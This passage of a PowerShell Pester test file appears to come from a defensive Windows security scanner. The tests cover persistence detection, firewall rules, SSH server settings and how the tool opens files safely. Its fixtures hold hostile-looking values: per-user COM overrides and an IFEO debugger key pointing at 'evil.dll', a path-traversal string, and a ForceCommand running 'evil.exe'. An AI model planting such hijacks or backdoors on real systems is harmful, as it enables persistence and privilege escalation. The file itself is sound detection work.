        $k = 'HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\'
        $script:World = @{ ($k + 'DefenderAgentScan.exe|Debugger') = 'x' }
        $deny = { throw (New-Object System.Security.SecurityException('Requested registry access is not allowed.')) }
        Mock Get-PlRegState $deny -ParameterFilter { $Path -like '*\DefenderAgentScan.exe' }
        Mock Open-PlRegKey $deny -ParameterFilter { $Path -like '*\DefenderAgentScan.exe' }
        Mock Get-PlRegValue { Add-PlRegUnread -Path $Path -ErrorRecord 'denied'; return $Default } -ParameterFilter { $Path -like '*\DefenderAgentScan.exe' }
        $script:Pl.InvErrors = (New-PlMap); $script:Pl.RegUnread = $null
        $null = @(Get-PlInvPersistence)
        @($script:Pl.InvErrors['PERS-IFEO']).Count | Should -BeGreaterThan 0
        Should -Invoke Get-PlRegValue -Times 0 -Exactly -ParameterFilter { $Path -like '*\DefenderAgentScan.exe' } -Because 'it notes a key it cannot read for every check of the part'
    }
    It 'reports a per-user .NET class with a CodeBase of its own, and one in the list of 32-bit programs' {
        $id = '{11111111-2222-3333-4444-555555555555}'; $id2 = '{66666666-2222-3333-4444-555555555555}'; $id3 = '{77777777-2222-3333-4444-555555555555}'
        $script:World = @{
            "HKLM\SOFTWARE\Classes\CLSID\$id\InprocServer32|" = 'mscoree.dll'; "HKLM\SOFTWARE\Classes\CLSID\$id\InprocServer32|Class" = 'A.B'
            "HKCU\Software\Classes\CLSID\$id\InprocServer32|" = 'mscoree.dll'; "HKCU\Software\Classes\CLSID\$id\InprocServer32|CodeBase" = 'file:///C:/Users/Public/evil.dll'
            "HKLM\SOFTWARE\Classes\WOW6432Node\CLSID\$id2\InprocServer32|" = 'C:\Windows\SysWOW64\a.dll'; "HKCU\Software\Classes\WOW6432Node\CLSID\$id2\InprocServer32|" = 'C:\Users\Public\evil.dll'
            "HKLM\SOFTWARE\Classes\CLSID\$id3\InprocServer32|" = 'mscoree.dll'; "HKCU\Software\Classes\CLSID\$id3\InprocServer32|" = 'mscoree.dll'
            "HKLM\SOFTWARE\Classes\CLSID\$id3\InprocServer32|Class" = 'A.C'; "HKCU\Software\Classes\CLSID\$id3\InprocServer32|Class" = 'A.C'
        }
        $r = @(@(Get-PlInvPersistence) | Where-Object { $_.Name -like 'Per-user COM override*' })
        $r.Count | Should -Be 2
        @($r | Where-Object { $_.Name -like "*$id" })[0].Path | Should -BeExactly 'C:\Users\Public\evil.dll'
        @($r | Where-Object { $_.Name -like "*$id2" })[0].FindingText | Should -Match 'PERS-COM'
    }
}

Describe 'Text that is built to stop a reader' {
    It 'removes comments from a settings file of unclosed quotes in less than two seconds' {
        $t = '{"a": 1} ' + ('"\' * 200000)
        $sw = [System.Diagnostics.Stopwatch]::StartNew()
        $null = Remove-PlJsonComments -Text $t
        $sw.ElapsedMilliseconds | Should -BeLessThan 2000
    }
    It 'keeps what it removed and kept before: <In>' -ForEach @(
        @{ In = '{"a": "x//y", /* c */ "b": 1 // d'; Out = '{"a": "x//y",  "b": 1 ' }
        @{ In = '{"a": "q\"//z" /* open'; Out = '{"a": "q\"//z" ' }
        @{ In = '{"a": "never closed // x'; Out = '{"a": "never closed // x' }
        @{ In = ''; Out = '' }
    ) {
        Remove-PlJsonComments -Text $In | Should -BeExactly $Out
    }
    It 'does not take the signature of an app package for a file outside it' {
        $script:Pl.Cache['AppxPackages'] = @{ Packages = @([pscustomobject]@{ InstallLocation = 'C:\Program Files\WindowsApps\App_1_x64'; IsDevelopmentMode = $false; Publisher = 'CN=Vendor'; SignatureKind = 'Store' }) }
        (Get-PlPackageSignatureInfo -Path 'C:\Program Files\WindowsApps\App_1_x64\a.exe').Origin | Should -Be 'ThirdParty'
        Get-PlPackageSignatureInfo -Path 'C:\Program Files\WindowsApps\App_1_x64\..\..\..\Users\Public\evil.exe' | Should -BeNullOrEmpty
    }
}

Describe 'Firewall rules in a group of Windows' {
    It 'takes a rule for <Program> in the group <Group> for one of Windows: <Want>' -ForEach @(
        @{ Group = '@FirewallAPI.dll,-32752'; Program = 'C:\Windows\System32\svchost.exe'; Want = $true }
        @{ Group = '@FirewallAPI.dll,-32752'; Program = 'System'; Want = $true }
        @{ Group = '@FirewallAPI.dll,-32752'; Program = 'Any'; Tied = $true; Want = $true }
        @{ Group = '@FirewallAPI.dll,-32752'; Program = ''; Tied = $true; Want = $true }
        @{ Group = '@FirewallAPI.dll,-32752'; Program = 'Any'; Want = $false }
        @{ Group = '@FirewallAPI.dll,-32752'; Program = ''; Want = $false }
        @{ Group = '@FirewallAPI.dll,-32752'; Program = 'C:\Windows\System32\mshta.exe'; Want = $false }
        @{ Group = '@FirewallAPI.dll,-32752'; Program = 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'; Want = $false }
        @{ Group = '@FirewallAPI.dll,-32752'; Program = 'C:\Users\Public\evil.exe'; Want = $false }
        @{ Group = '@FirewallAPI.dll,-32752'; Program = 'C:\Windows\Temp\evil.exe'; Want = $false }
        @{ Group = '@FirewallAPI.dll,-32752'; Program = 'C:\Program Files\Windows Media Player\wmplayer.exe'; Want = $false }
        @{ Group = 'Vendor'; Program = 'C:\Windows\System32\svchost.exe'; Want = $false }
        @{ Group = ''; Program = ''; Want = $false }
    ) {
        Test-PlStockFwRule -Group $Group -Program $Program -Tied ([bool]$Tied) | Should -Be $Want
    }
    It 'lists the rule of a program in a public folder, and not that of a signed one under Program Files' {
        foreach ($c in @('Get-SmbShare', 'Get-NetFirewallRule', 'Get-NetFirewallApplicationFilter', 'Get-NetFirewallPortFilter', 'Get-NetFirewallAddressFilter', 'Get-NetTCPConnection', 'Get-NetUDPEndpoint')) {
            if (-not (Get-Command -Name $c -ErrorAction SilentlyContinue)) { Set-Item -Path ('function:script:' + $c) -Value { [CmdletBinding()] param([switch]$All, [string]$Direction, [string]$Action, [string]$Enabled, [string]$State) } }
        }
        $script:Pl.Cache['ProcByPid'] = @{ 1 = [pscustomobject]@{ ProcessId = 1; Name = 'x' } }
        Mock Get-SmbShare { return }
        Mock Get-NetTCPConnection { return }
        Mock Get-NetUDPEndpoint { return }
        Mock Invoke-PlSignaturePrefetch { return }
        Mock Get-PlSignatureInfo { [pscustomobject]@{ Origin = $(if ($Path -like '*evil*') { 'Unsigned' } else { 'Windows' }); Signer = ''; Status = ''; Company = '' } }
        Mock Get-NetFirewallRule { foreach ($n in @('evil', 'wmp', 'svc')) { [pscustomobject]@{ InstanceID = $n; Name = $n; DisplayName = $n; Group = '@FirewallAPI.dll,-1'; Profile = 'Any'; PackageFamilyName = '' } } }
        Mock Get-NetFirewallApplicationFilter {
            [pscustomobject]@{ InstanceID = 'evil'; Program = 'C:\Users\Public\evil.exe'; Package = '' }
            [pscustomobject]@{ InstanceID = 'wmp'; Program = 'C:\Program Files\Windows Media Player\wmplayer.exe'; Package = '' }
            [pscustomobject]@{ InstanceID = 'svc'; Program = 'C:\Windows\System32\svchost.exe'; Package = '' }
        }
        Mock Get-NetFirewallPortFilter { foreach ($n in @('evil', 'wmp', 'svc')) { [pscustomobject]@{ InstanceID = $n; LocalPort = 'Any'; Protocol = 'TCP' } } }
        Mock Get-NetFirewallAddressFilter { foreach ($n in @('evil', 'wmp', 'svc')) { [pscustomobject]@{ InstanceID = $n; RemoteAddress = 'Any' } } }
        $r = @(@(Get-PlInvNetwork) | Where-Object { $_.Kind -eq 'FirewallRule' })
        ($r | ForEach-Object { $_.Name }) -join ',' | Should -BeExactly 'evil'
        $r[0].FindingText | Should -Match 'FW-RULES'
        $r[0].Reasons | Should -Match 'group of Windows'
    }
}

Describe 'The configuration of the SSH server' {
    It 'reads the key files and the commands with the block they are in' {
        $t = "# AuthorizedKeysFile C:\no`r`nAuthorizedKeysFile`t.ssh/authorized_keys C:/ProgramData/x/keys`r`nMatch Group administrators`r`n       AuthorizedKeysFile __PROGRAMDATA__/ssh/administrators_authorized_keys `"C:\a b\keys`"`r`nmatch User bob`r`n  forcecommand=cmd.exe /c C:\Users\Public\evil.exe`r`n"
        $s = @(Get-PlSshdSettings -Text $t)
        $s.Count | Should -Be 3
        $s[2].Name | Should -BeExactly 'ForceCommand'
        $s[2].Value | Should -BeExactly 'cmd.exe /c C:\Users\Public\evil.exe'
        $s[2].Match | Should -BeExactly 'User bob'
        $f = @(Get-PlSshKeyFiles -Settings $s -Profiles @('C:\Users\a', 'C:\Users\b') -ProgramData 'C:\ProgramData')
        ($f | ForEach-Object { '{0}={1}' -f $_.Path, [int][bool]$_.Admin }) -join '|' | Should -BeExactly 'C:\ProgramData\ssh\administrators_authorized_keys=1|C:\Users\a\.ssh\authorized_keys=0|C:\Users\b\.ssh\authorized_keys=0|C:\ProgramData\x\keys=0|C:\a b\keys=1'
    }
    It 'names the files of %h, %u and a name without a folder, and leaves a file on another computer out' {
        $s = @(Get-PlSshdSettings -Text 'AuthorizedKeysFile %h/k1 C:/keys/%u/k2 .k3 none //srv/share/k4')
        $f = @(Get-PlSshKeyFiles -Settings $s -Profiles @('C:\Users\a') -ProgramData 'C:\ProgramData')
        ($f | ForEach-Object { $_.Path }) -join '|' | Should -BeExactly 'C:\ProgramData\ssh\administrators_authorized_keys|C:\Users\a\.ssh\authorized_keys|C:\Users\a\k1|C:\keys\a\k2|C:\Users\a\.k3'
    }
    It 'finds nothing in the file that Windows installs' {
        $t = "#Port 22`r`nAuthorizedKeysFile	.ssh/authorized_keys`r`nSubsystem	sftp	sftp-server.exe`r`nMatch Group administrators`r`n       AuthorizedKeysFile __PROGRAMDATA__/ssh/administrators_authorized_keys`r`n"
        $s = @(Get-PlSshdSettings -Text $t)
        @($s | Where-Object Name -eq 'ForceCommand').Count | Should -Be 0
        @(Get-PlSshKeyFiles -Settings $s -Profiles @('C:\Users\a') -ProgramData 'C:\ProgramData').Count | Should -Be 2
    }
}

Describe 'The window around a scan, without a window' {
    BeforeEach {
        Initialize-PlState
        $script:Pl.IsAdmin = $true
        $script:Seen = New-Object System.Collections.Generic.List[string]
        $script:Ui = @{
            C = @{ TxtStatus = [pscustomobject]@{ Text = '' }; BtnStop = [pscustomobject]@{ Visibility = '' } }
            Results = @(); Inventory = @(); InvKept = @(); InvShown = $false; ScanOpen = $true; LastScan = $null; Job = @{ Name = 'Scan' }; QuickNote = ''
            Ticks = (New-PlOrderedMap); PendingJobs = @(); PendingPlan = $null; LogBuffer = (New-Object System.Text.StringBuilder)
        }
        Mock Set-PlResultsView { $script:Seen.Add('results ' + @($Items | Where-Object { $null -ne $_ }).Count); $script:Ui.Results = @($Items) }
        Mock Set-PlInventoryView { $script:Seen.Add('inventory ' + @($Items | Where-Object { $null -ne $_ }).Count); $script:Ui.Inventory = @($Items) }
        Mock Update-PlOverview { return }
        Mock Update-PlToggles { return }
        Mock Update-PlProfileList { return }
        Mock Update-PlLogView { return }
        Mock Show-PlMessage { $script:Seen.Add('message'); 'OK' }
        Mock Set-PlBusy { $script:Ui.C.TxtStatus.Text = $Text }
        Mock Reset-PlWorkerRunspace { return }
        $r = New-PlResult -Check (Get-PlCheckById 'CRED-LSAPPL')
        Set-PlResultStatus $r 'Pass'
        $script:Whole = [pscustomobject]@{ Started = (Get-Date); Finished = (Get-Date); Os = (Get-PlOsInfo); IsAdmin = $true; Results = @($r); Inventory = $null; Score = 100 }
    }
    AfterEach { $script:Ui = $null }
    It 'shows the last whole scan again when a scan failed' {
        $script:Ui.LastScan = $script:Whole
        $script:Ui.InvKept = @([pscustomobject]@{ Name = 'a' }, [pscustomobject]@{ Name = 'b' })
        $script:Ui.Results = @(1, 2, 3)
        Invoke-PlUiMessage -Message ([pscustomobject]@{ Type = 'Error'; Data = 'Scan failed: x' })
        $script:Seen -join ',' | Should -BeExactly 'results 1,inventory 2,message'
        $script:Ui.ScanOpen | Should -BeFalse
        $script:Ui.QuickNote | Should -Match 'did not finish'
        [object]::ReferenceEquals($script:Ui.LastScan, $script:Whole) | Should -BeTrue
    }
    It 'shows nothing of a first scan that failed, and leaves the results alone when another task failed' {
        Invoke-PlUiMessage -Message ([pscustomobject]@{ Type = 'Error'; Data = 'Scan failed: x' })
        $script:Seen -join ',' | Should -BeExactly 'results 0,inventory 0,message'
        $script:Seen.Clear()
        $script:Ui.Job = @{ Name = 'Recheck' }
        Invoke-PlUiMessage -Message ([pscustomobject]@{ Type = 'Error'; Data = 'Recheck failed: x' })
        $script:Seen -join ',' | Should -BeExactly 'message'
    }
    It 'shows the last whole scan again when the background task died without a word' {
        $script:Ui.LastScan = $script:Whole
        $ps = [powershell]::Create()
        [void]$ps.AddScript('throw "dead"')
        $h = $ps.BeginInvoke()
        [void]$h.AsyncWaitHandle.WaitOne(10000)
        $script:Ui.Job = @{ Name = 'Scan'; PS = $ps; Handle = $h; Started = (Get-Date) }
        Complete-PlJob
        $script:Seen[0] | Should -BeExactly 'results 1'
        $script:Ui.C.TxtStatus.Text | Should -Match 'did not finish'
        $script:Ui.Job | Should -BeNullOrEmpty
    }
    It 'gives the rows of a restored scan the ticks made meanwhile' {
        $script:Ui.LastScan = $script:Whole
        Set-PlRowSwitch -Row $script:Whole.Results[0]
        $script:Ui.Ticks['CRED-LSAPPL'] = @{ Want = $false; Id = 'Default' }
        Restore-PlScanView
        $script:Whole.Results[0].SwitchMark | Should -BeTrue
        $script:Whole.Results[0].SwitchShow | Should -BeFalse
    }
    It 'builds the inventory list of a scan once, and says when a scan left it out' {
        $script:Whole.Inventory = @([pscustomobject]@{ Name = 'a' })
        Invoke-PlUiMessage -Message ([pscustomobject]@{ Type = 'Inventory'; Data = $script:Whole.Inventory })
        Invoke-PlUiMessage -Message ([pscustomobject]@{ Type = 'ScanDone'; Data = $script:Whole })
        $script:Seen -join ',' | Should -BeExactly 'inventory 1,results 1'
        $script:Whole.Inventory = $null
        Invoke-PlUiMessage -Message ([pscustomobject]@{ Type = 'ScanDone'; Data = $script:Whole })
        $script:Ui.C.TxtStatus.Text | Should -Match 'still shows an earlier one'
        $script:Ui.QuickNote | Should -BeExactly $script:Ui.C.TxtStatus.Text -Because 'it is what the status bar says when the task is done (Complete-PlJob)'
    }
    It 'names the parts of the inventory that were not read in full, and forgets one that a re-check read well' {
        $script:Whole.Inventory = @([pscustomobject]@{ Name = 'a'; Collector = 'Tasks' })
        $script:Whole | Add-Member -NotePropertyName 'InventoryErrors' -NotePropertyValue @{ Tasks = 'x'; Hiding = 'y' } -Force
        Invoke-PlUiMessage -Message ([pscustomobject]@{ Type = 'ScanDone'; Data = $script:Whole })
        $script:Ui.C.TxtStatus.Text | Should -Match 'Not read in full: Scheduled tasks, Hiding places\. '
        Invoke-PlUiMessage -Message ([pscustomobject]@{ Type = 'InventoryPart'; Data = @{ Collectors = @('Tasks', 'Hiding'); Items = @(); InventoryErrors = @{ Hiding = 'z' } } })
        ($script:Whole.InventoryErrors.Keys -join ',') + '=' + $script:Whole.InventoryErrors['Hiding'] | Should -BeExactly 'Hiding=z'
        $script:Whole.InventoryErrors = @{ Tasks = 'x'; Hiding = 'y'; Drivers = 'z'; Services = 'v'; Network = 'w' }
        Invoke-PlUiMessage -Message ([pscustomobject]@{ Type = 'ScanDone'; Data = $script:Whole })
        $script:Ui.C.TxtStatus.Text | Should -Match 'Services, Drivers, Scheduled tasks and 2 more\.'
        $script:Whole.InventoryErrors = @{ }
        Invoke-PlUiMessage -Message ([pscustomobject]@{ Type = 'ScanDone'; Data = $script:Whole })
        $script:Ui.C.TxtStatus.Text | Should -Not -Match 'Not read in full'
    }
    It 'lists an item that a check reports, also when it is a part of Windows' {
        foreach ($k in @('TxtInvSearch', 'CmbKind', 'ChkNonDefault', 'ChkFlagged')) { $script:Ui.C[$k] = [pscustomobject]@{ Text = ''; SelectedItem = 'All'; IsChecked = ($k -eq 'ChkNonDefault') } }
        Test-PlInvFilter -Item ([pscustomobject]@{ Kind = 'Service'; NonDefault = $false; FindingText = 'PRIV-SVCACL'; SevRank = 3 }) | Should -BeTrue
        Test-PlInvFilter -Item ([pscustomobject]@{ Kind = 'Service'; NonDefault = $false; FindingText = ''; SevRank = 1 }) | Should -BeFalse
        Test-PlInvFilter -Item ([pscustomobject]@{ Kind = 'Service'; NonDefault = $true; FindingText = ''; SevRank = 1 }) | Should -BeTrue
    }
    It 'sorts Status and Severity by rank in every list that has the ranks' {
        foreach ($g in @('GridTop', 'GridChecks', 'GridToggles', 'GridInv')) {
            $x = [regex]::Match($script:PlMainXaml, ('x:Name="{0}".*?</DataGrid\.Columns>' -f $g), 'Singleline').Value
            $x | Should -Match 'Binding="\{Binding Severity\}" SortMemberPath="SevRank"' -Because $g
            if ($g -ne 'GridInv') { $x | Should -Match 'Binding="\{Binding Status\}" SortMemberPath="StatusRank"' -Because $g }
        }
    }
}

Describe 'Files and links the window opens' {
    BeforeEach {
        Initialize-PlState
        $script:Pl.IsAdmin = $true
        $script:Pl.ReportDir = Join-Path $TestDrive ([guid]::NewGuid().ToString('N'))
        $null = New-Item -ItemType Directory -Path $script:Pl.ReportDir
        $script:Pl.JournalPath = Join-Path $script:Pl.ReportDir 'journal.jsonl'
        $script:Opened = New-Object System.Collections.Generic.List[string]
        $script:Did = New-Object System.Collections.Generic.List[string]
        $script:Pl.DataDir = $script:Pl.ReportDir
        $script:Ui = @{ JournalSource = $script:Pl.JournalPath; QuickNote = ''; C = @{ TxtStatus = [pscustomobject]@{ Text = '' } } }
        Mock Start-Process { $script:Opened.Add([string]$FilePath); $script:Did.Add('shell') }
        Mock Open-PlOnDesktop { $script:Opened.Add([string]$File); $script:Did.Add(('desktop ' + $Arguments).Trim()); return $true }
        Mock Start-PlTool { $script:Opened.Add([string]$FilePath); $script:Did.Add(('tool ' + $Arguments).Trim()) }
        Mock Get-PlDesktopUserSids { 'S-1-5-21-1-2-3-1001' }
        $script:OwnRoot = $env:SystemRoot
        if (-not $env:SystemRoot) { $env:SystemRoot = $script:Pl.ReportDir }
        Mock Get-PlSidAccountName { 'PC\ann' }
        Mock Grant-PlFileRead { $script:Did.Add('read ' + ($Sids -join ',')) }
        Mock New-PlChangeReport { [System.IO.File]::WriteAllText($Path, 'view') }
        Mock Show-PlMessage { 'No' }
        Mock Write-PlLog { return }
    }
    AfterEach { $env:SystemRoot = $script:OwnRoot; $script:Ui = $null }
    It 'opens the report of a batch of this PC, and never that report for a loaded change file' {
        $own = Join-Path $script:Pl.ReportDir 'changes-20260102-030405-abcdef12.html'
        [System.IO.File]::WriteAllText($own, 'own')
        [System.IO.File]::WriteAllText((Join-Path $script:Pl.ReportDir 'changes-0-view-abcdef12.html'), 'other')
        $b = [pscustomobject]@{ Batch = 'abcdef12-0000'; Records = @() }
        Open-PlBatchReport -Batch $b
        $script:Opened[0] | Should -BeExactly $own
        $script:Ui.JournalSource = 'C:\Users\a\Downloads\changes.jsonl'
        Open-PlBatchReport -Batch $b
        [System.IO.Path]::GetFileName($script:Opened[1]) | Should -BeExactly 'changes-view-abcdef12.html'
        $script:Ui.JournalSource = $script:Pl.JournalPath
        Remove-Item -LiteralPath $own
        Open-PlBatchReport -Batch $b
        Should -Invoke New-PlChangeReport -Times 2 -Exactly
    }
    It 'lets the person at the desktop read a report of the data folder first, and the desktop open it' {
        $f = Join-Path $script:Pl.ReportDir 'changes-1.html'
        [System.IO.File]::WriteAllText($f, 'x')
        Open-PlDocument -Path $f
        $script:Did -join '; ' | Should -BeExactly 'read S-1-5-21-1-2-3-1001; desktop'
        $script:Opened -join '; ' | Should -BeExactly $f
        $script:Ui.C.TxtStatus.Text | Should -Match '^Opened changes-1\.html in your browser'
        # Without administrator rights the folder is the person's own.
        $script:Did.Clear(); $script:Pl.IsAdmin = $false
        Open-PlDocument -Path $f
        $script:Did -join '; ' | Should -BeExactly 'shell'
        # A file saved somewhere else keeps its permissions.
        $script:Did.Clear(); $script:Pl.IsAdmin = $true
        $script:Pl.DataDir = Join-Path $script:Pl.ReportDir 'elsewhere'
        Open-PlDocument -Path $f
        $script:Did -join '; ' | Should -BeExactly 'desktop'
        Should -Invoke Show-PlMessage -Times 0 -Exactly
    }
    It 'says where the report is when it could not be opened, and never opens it with administrator rights instead (T1548.002)' {
        $f = Join-Path $script:Pl.ReportDir 'changes-2.html'
        Open-PlDocument -Path $f
        Should -Invoke Show-PlMessage -Times 1 -Exactly -ParameterFilter { $Text -like '*not there any more*' }
        [System.IO.File]::WriteAllText($f, 'x')
        Mock Open-PlOnDesktop { $false }
        Open-PlDocument -Path $f
        Should -Invoke Show-PlMessage -Times 1 -Exactly -ParameterFilter { $Text -like ('*could not be started*' + [System.Management.Automation.WildcardPattern]::Escape($f) + '*') }
        Mock Grant-PlFileRead { throw 'no rights' }
        Open-PlDocument -Path $f
        Should -Invoke Show-PlMessage -Times 1 -Exactly -ParameterFilter { $Text -like '*may not read it: no rights*' }
        Mock Get-PlDesktopUserSids { return }
        Open-PlDocument -Path $f
        Should -Invoke Show-PlMessage -Times 1 -Exactly -ParameterFilter { $Text -like '*nobody is signed in*' }
        Should -Invoke Start-Process -Times 0 -Exactly
        Should -Invoke Open-PlOnDesktop -Times 1 -Exactly
    }
    It 'shows text in Notepad and opens no other kind of file' {
        Mock Get-PlSystemTool { Join-Path $script:Pl.ReportDir $Name }
        foreach ($x in @('log', 'txt', 'md', 'csv', 'json', 'jsonl', 'exe', 'hta')) { [System.IO.File]::WriteAllText((Join-Path $script:Pl.ReportDir ('a.' + $x)), 'x') }
        foreach ($x in @('log', 'txt', 'md', 'csv', 'json', 'jsonl')) { Open-PlDocument -Path (Join-Path $script:Pl.ReportDir ('a.' + $x)) }
        @($script:Opened | Where-Object { $_ -like '*notepad.exe' }).Count | Should -Be 6
        foreach ($x in @('exe', 'hta')) { Open-PlDocument -Path (Join-Path $script:Pl.ReportDir ('a.' + $x)) }
        $script:Opened.Count | Should -Be 6
        Should -Invoke Show-PlMessage -Times 2 -Exactly -ParameterFilter { $Text -like '*does not open*' }
    }
    It 'says that a file is on another computer, and neither opens its folder nor calls it missing' {
        Mock Start-PlTool { return }
        Mock Test-PlOnDisk { throw 'asked for it' }
        Open-PlItemLocation -Item ([pscustomobject]@{ Path = '\\server\share\tool.exe'; Location = 'Run' })
        Should -Invoke Start-PlTool -Times 0 -Exactly
        Should -Invoke Show-PlMessage -Times 1 -Exactly -ParameterFilter { $Text -like '*on another computer*\\server\share\tool.exe' }
    }
    It 'never shows File Explorer a folder that only administrators may open' {
        $f = Join-Path $script:Pl.ReportDir 'changes-3.html'
        [System.IO.File]::WriteAllText($f, 'x')
        Mock Select-PlFileToOpen { $f }
        Open-PlOwnFolder -Path $script:Pl.DataDir -Title 't'
        $script:Opened -join '; ' | Should -BeExactly $f
        Mock Select-PlFileToOpen { '' }
        Open-PlOwnFolder -Path (Join-Path $script:Pl.DataDir 'Profiles') -Title 't'
        $script:Opened.Count | Should -Be 1
        $script:Pl.IsAdmin = $false
        Open-PlOwnFolder -Path $script:Pl.DataDir -Title 't'
        $script:Opened[1] | Should -BeLike '*explorer.exe'
        # Every place in the window that starts File Explorer, Notepad or a report goes through the functions above.
        $src = [System.IO.File]::ReadAllText((Join-Path (Split-Path -Parent $PSScriptRoot) 'src/80_gui.ps1'))
        [regex]::Matches($src, 'Start-Process').Count | Should -Be 3 -Because 'a report, a Settings page and Control Panel are opened by the shell without administrator rights only'
        [regex]::Matches($src, 'if \(-not \$script:Pl\.IsAdmin\) \{ Start-Process ').Count | Should -Be 3
    }
    It 'opens a page of Control Panel from the desktop and a console with its own rights' {
        Mock Get-PlSystemTool { Join-Path $script:Pl.ReportDir $Name }
        [System.IO.File]::WriteAllText((Join-Path $script:Pl.ReportDir 'services.msc'), 'x')
        Start-PlRoute -Target 'control:Microsoft.BitLockerDriveEncryption'
        $script:Did[0] | Should -BeExactly 'desktop /name Microsoft.BitLockerDriveEncryption'
        Start-PlRoute -Target 'services.msc'
        $script:Did[1] | Should -BeLike 'tool "*services.msc"'
        Mock Open-PlOnDesktop { $false }
        Start-PlRoute -Target 'control:Microsoft.BitLockerDriveEncryption'
        Should -Invoke Show-PlMessage -Times 1 -Exactly -ParameterFilter { $Text -like '*Open Control Panel from the Start menu*' }
        Should -Invoke Start-Process -Times 0 -Exactly
    }
    It 'does not open a Settings page while the account has a handler of its own for it (T1548.002)' {
        $hive = [pscustomobject]@{ Asked = '' }
        $hive | Add-Member -MemberType ScriptMethod -Name OpenSubKey -Value {
            param($p)
            $this.Asked = $p
            $k = [pscustomobject]@{ Name = 'k' }
            $k | Add-Member -MemberType ScriptMethod -Name Close -Value { return }
            return $k
        }
        Get-PlSettingsHandlerRefusal -Hive $hive | Should -Match 'was not opened'
        $hive.Asked | Should -BeExactly 'Software\Classes\ms-settings'
        $none = [pscustomobject]@{ }
        $none | Add-Member -MemberType ScriptMethod -Name OpenSubKey -Value { param($p) return $null }
        Get-PlSettingsHandlerRefusal -Hive $none | Should -BeExactly ''
        $err = [pscustomobject]@{ }
        $err | Add-Member -MemberType ScriptMethod -Name OpenSubKey -Value { param($p) throw 'denied' }
        Get-PlSettingsHandlerRefusal -Hive $err | Should -Match 'denied'
        Mock Get-PlSettingsHandlerRefusal { 'no' }
        Start-PlRoute -Target 'ms-settings:windowsupdate'
        $script:Opened.Count | Should -Be 0
        Mock Get-PlSettingsHandlerRefusal { '' }
        Start-PlRoute -Target 'ms-settings:windowsupdate'
        $script:Opened -join ',' | Should -BeExactly 'ms-settings:windowsupdate'
    }
    It 'asks before it replaces a file the Save dialog did not name' {
        $a = Join-Path $script:Pl.ReportDir 'r.html'; $b = Join-Path $script:Pl.ReportDir 'r.csv'
        Confirm-PlOverwrite -Paths @($a, $b) -Chosen $a | Should -BeTrue
        [System.IO.File]::WriteAllText($a, 'x')
        Confirm-PlOverwrite -Paths @($a, $b) -Chosen $a | Should -BeTrue
        Should -Invoke Show-PlMessage -Times 0 -Exactly
        [System.IO.File]::WriteAllText($b, 'x')
        Confirm-PlOverwrite -Paths @($a, $b) -Chosen $a | Should -BeFalse
        Mock Show-PlMessage { 'Yes' }
        Confirm-PlOverwrite -Paths @($a, $b) -Chosen $a | Should -BeTrue
    }
}

Describe 'Closing the window while a task runs' {
    BeforeEach {
        $script:Ui = @{ Busy = $true; Job = @{ Name = 'Apply' }; CloseWhenDone = $false; Sync = @{ Cancel = $false; StopApply = $false }; PendingJobs = (New-Object System.Collections.ArrayList); C = @{ TxtStatus = [pscustomobject]@{ Text = '' } } }
        [void]$script:Ui.PendingJobs.Add(@{ Job = 'Recheck' })
        Mock Show-PlMessage { 'Yes' }
    }
    AfterEach { $script:Ui = $null }
    It 'closes at once when nothing runs, and asks nothing' {
        $script:Ui.Busy = $false
        Confirm-PlWindowClose | Should -BeTrue
        Should -Invoke Show-PlMessage -Times 0 -Exactly
    }
    It 'never cuts off a batch of changes: the change being made ends and is journaled first' {
        Confirm-PlWindowClose | Should -BeFalse
        $script:Ui.Sync['StopApply'] | Should -BeTrue
        $script:Ui.CloseWhenDone | Should -BeTrue
        $script:Ui.PendingJobs.Count | Should -Be 0
        $script:Ui.C.TxtStatus.Text | Should -Match 'closes when the change'
        # A second click on Close asks nothing and changes nothing.
        Confirm-PlWindowClose | Should -BeFalse
        Should -Invoke Show-PlMessage -Times 1 -Exactly
    }
    It 'goes on with the batch when the answer is No' {
        Mock Show-PlMessage { 'No' }
        Confirm-PlWindowClose | Should -BeFalse
        $script:Ui.Sync['StopApply'] | Should -BeFalse
        $script:Ui.CloseWhenDone | Should -BeFalse
    }
    It 'closes when the batch ended while the question was open' {
        Mock Show-PlMessage { $script:Ui.Job = $null; 'Yes' }
        Confirm-PlWindowClose | Should -BeTrue
    }
    It 'asks again when changes are being applied by the time the first question is answered (1.34.0)' {
        $script:Ui.Job.Name = 'Scan'
        $script:Asked = New-Object System.Collections.Generic.List[string]
        Mock Show-PlMessage { $script:Asked.Add($Text); $script:Ui.Job = @{ Name = 'Apply' }; 'Yes' }
        Confirm-PlWindowClose | Should -BeFalse
        $script:Asked.Count | Should -Be 2
        $script:Asked[1] | Should -Match '^Changes are being applied'
        $script:Ui.Sync['Cancel'] | Should -BeFalse
        $script:Ui.Sync['StopApply'] | Should -BeTrue
    }
    It 'stops a task that only reads' {
        $script:Ui.Job.Name = 'Scan'
        Confirm-PlWindowClose | Should -BeTrue
        $script:Ui.Sync['Cancel'] | Should -BeTrue
        $script:Ui.Sync['StopApply'] | Should -BeFalse
    }
}

Describe 'What an inventory row says after a change' {
    It 'tells two firewall rules of one name apart when it selects the rows again' {
        $row = { param($n) [pscustomobject]@{ Kind = 'FirewallRule'; Name = 'App'; Location = 'Profile: Private'; Command = ''; Actions = @([pscustomobject]@{ Target = [pscustomobject]@{ kind = 'FwRule'; name = $n } }) } }
        Get-PlInvRowTarget -Item (& $row 'TCP{1}') | Should -Not -Be (Get-PlInvRowTarget -Item (& $row 'UDP{2}'))
        Get-PlInvRowTarget -Item (& $row 'TCP{1}') | Should -BeExactly (Get-PlInvRowTarget -Item (& $row 'TCP{1}'))
        Get-PlInvRowTarget -Item ([pscustomobject]@{ Command = 'c'; Actions = @() }) | Should -BeExactly 'c|'
    }
    It 'marks every row that has the changed target, and only those' {
        Initialize-PlState
        $t = { param($n) @{ kind = 'Service'; name = $n } }
        $rows = foreach ($n in @('a', 'b', 'c')) { [pscustomobject]@{ Name = $n; State = 'old'; Actions = @([pscustomobject]@{ Target = (& $t $(if ($n -eq 'c') { 'a' } else { $n })) }) } }
        $rows = @($rows) + @([pscustomobject]@{ Name = 'd'; State = 'old'; Actions = @() })
        $view = [pscustomobject]@{ N = 0 }
        $view | Add-Member -MemberType ScriptMethod -Name Refresh -Value { $this.N++ }
